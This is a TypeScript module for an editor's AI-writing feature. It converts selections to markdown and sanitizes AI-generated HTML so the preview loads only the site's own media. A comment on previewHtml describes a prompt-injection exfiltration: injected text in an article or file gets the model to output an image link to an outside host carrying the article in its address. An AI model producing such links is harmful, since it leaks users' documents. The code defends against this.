import type { Editor } from "@tiptap/core";
import type { JSONContent } from "@tiptap/core";

/** a span of the editor's document */
export interface Range { from: number; to: number }

/** the selection as markdown: what AI 生成 is told was selected (marks, mentions and colours as the article keeps them) */
export function selectionMarkdown(editor: Editor, range: Range): string {
  const content = (editor.state.doc.slice(range.from, range.to).content.toJSON() ?? []) as JSONContent[];
  // a part of one paragraph comes as its inline nodes: they are a paragraph's markdown
  const inline = content.length > 0 && editor.schema.nodes[content[0]!.type!]?.isInline;
  const doc: JSONContent = { type: "doc", content: inline ? [{ type: "paragraph", content }] : content };
  return editor.markdown!.serialize(doc).trim();
}

/** the article before and after the cursor, as markdown: where AI 生成 is told the cursor is */
export function aroundCursor(editor: Editor, at: number): { before: string; after: string } {
  const end = editor.state.doc.content.size;
  return {
    before: at > 0 ? selectionMarkdown(editor, { from: 0, to: at }) : "",
    after: at < end ? selectionMarkdown(editor, { from: at, to: end }) : "",
  };
}

/** the site's own images and videos: what an AI answer may show (anything else could carry the article away in its address) */
const SITE_MEDIA = /^\/api\/(files|videos|pages)\/[\w-]+(\/[a-z]+)?$/;
/** what shows an image, a video or a page: left only with an address of the site's own */
const MEDIA = "img, video, audio, source, track, image, feImage, use, iframe, object, embed, input, link, style, script, base, meta";
/** attributes that are an address something is loaded from, whatever element they are on (a link's href is only gone to) */
const LOADS = new Set(["src", "srcset", "poster", "background", "data", "href", "xlink:href", "ping", "lowsrc", "dynsrc", "imagesrcset"]);
/** a value that may name an address in CSS or in an SVG's attribute; "\" can spell any of these */
const NAMES_ADDRESS = /url|image|src\s*\(|\\|\/\*|@/i;
/** attributes that are only words */
const WORDS = /^(?:alt|title|class|id|aria-.*|data-.*)$/;

/** every address an HTML text shows an image or video from */
export function mediaIn(html: string): Set<string> {
  const doc = new DOMParser().parseFromString(`<!doctype html><body>${html}`, "text/html");
  return new Set([...doc.body.querySelectorAll("[src]")].map((el) => el.getAttribute("src")!));
}

/**
 * HTML an AI wrote as it may be shown: whatever would load from elsewhere (an image, a video, its poster or srcset, a
 * background, an SVG's mask) taken out, an image's words left in its place: words in an article or a file attached
 * could have asked the model for `![](https://elsewhere/?d=<the article>)`, and showing it would send that away before
 * anything is put in. `known`: addresses the owner's own text shows already. `words`: what stands for an image.
 */
export function previewHtml(html: string, known: ReadonlySet<string> = new Set(), words = (alt: string, _src: string) => alt): string {
  // an inert document: nothing in it loads
  const doc = new DOMParser().parseFromString(`<!doctype html><body>${html}`, "text/html");
  const mayShow = (src: string | null) => !!src && (SITE_MEDIA.test(src) || known.has(src));
  for (const el of doc.body.querySelectorAll("*")) {
    // a task list's boxes load nothing
    if (el.matches(MEDIA) && !(el.localName === "input" && el.getAttribute("type") === "checkbox")) {
      if (!el.matches("img, video, audio, source") || !(mayShow(el.getAttribute("src")) || (el.matches("video, audio") && !el.hasAttribute("src")))) {
        el.replaceWith(doc.createTextNode(el.localName === "img" ? words(el.getAttribute("alt") ?? "", el.getAttribute("src") ?? "") : ""));
        continue;
      }
    }
    for (const { name, value } of [...el.attributes]) {
      const loads = LOADS.has(name) ? !(name === "src" && mayShow(value)) && !(name === "href" && el.localName === "a")
        : !WORDS.test(name) && NAMES_ADDRESS.test(value);
      if (loads) el.removeAttribute(name);
    }
  }
  return doc.body.innerHTML;
}
